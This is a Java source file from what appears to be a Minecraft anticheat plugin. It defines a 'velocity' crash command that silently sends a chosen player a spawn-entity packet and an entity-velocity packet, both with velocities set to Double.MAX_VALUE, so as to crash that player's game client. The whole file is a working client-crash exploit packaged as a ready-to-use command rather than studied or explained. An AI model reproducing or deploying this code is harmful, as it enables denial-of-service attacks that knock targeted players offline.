package dev.florium.anticheat.commands.impl.crash.impl;

import com.github.retrooper.packetevents.PacketEvents;
import com.github.retrooper.packetevents.protocol.entity.type.EntityTypes;
import com.github.retrooper.packetevents.util.Vector3d;
import com.github.retrooper.packetevents.wrapper.play.server.WrapperPlayServerEntityVelocity;
import com.github.retrooper.packetevents.wrapper.play.server.WrapperPlayServerSpawnEntity;
import io.github.retrooper.packetevents.util.SpigotConversionUtil;
import org.bukkit.entity.Player;
import dev.florium.anticheat.commands.arguments.ArgumentSchema;
import dev.florium.anticheat.commands.arguments.ParsedArguments;
import dev.florium.anticheat.commands.impl.crash.ICrash;

public class VelocityCrash implements ICrash {
    @Override
    public ArgumentSchema arguments() {
        return ArgumentSchema.empty();
    }

    @Override
    public void process(Player target, ParsedArguments args) {
        double v = Double.MAX_VALUE;
        Vector3d d = new Vector3d(v, v, v);
        WrapperPlayServerSpawnEntity spawn = new WrapperPlayServerSpawnEntity(3_000_000, null, EntityTypes.ARMOR_STAND, SpigotConversionUtil.fromBukkitLocation(target.getLocation()), 0, 0, d);
        WrapperPlayServerEntityVelocity packet = new WrapperPlayServerEntityVelocity(target.getEntityId(), d);
        PacketEvents.getAPI().getPlayerManager().sendPacketSilently(target, spawn);
        PacketEvents.getAPI().getPlayerManager().sendPacketSilently(target, packet);
    }

    @Override
    public String name() {
        return "velocity";
    }
}
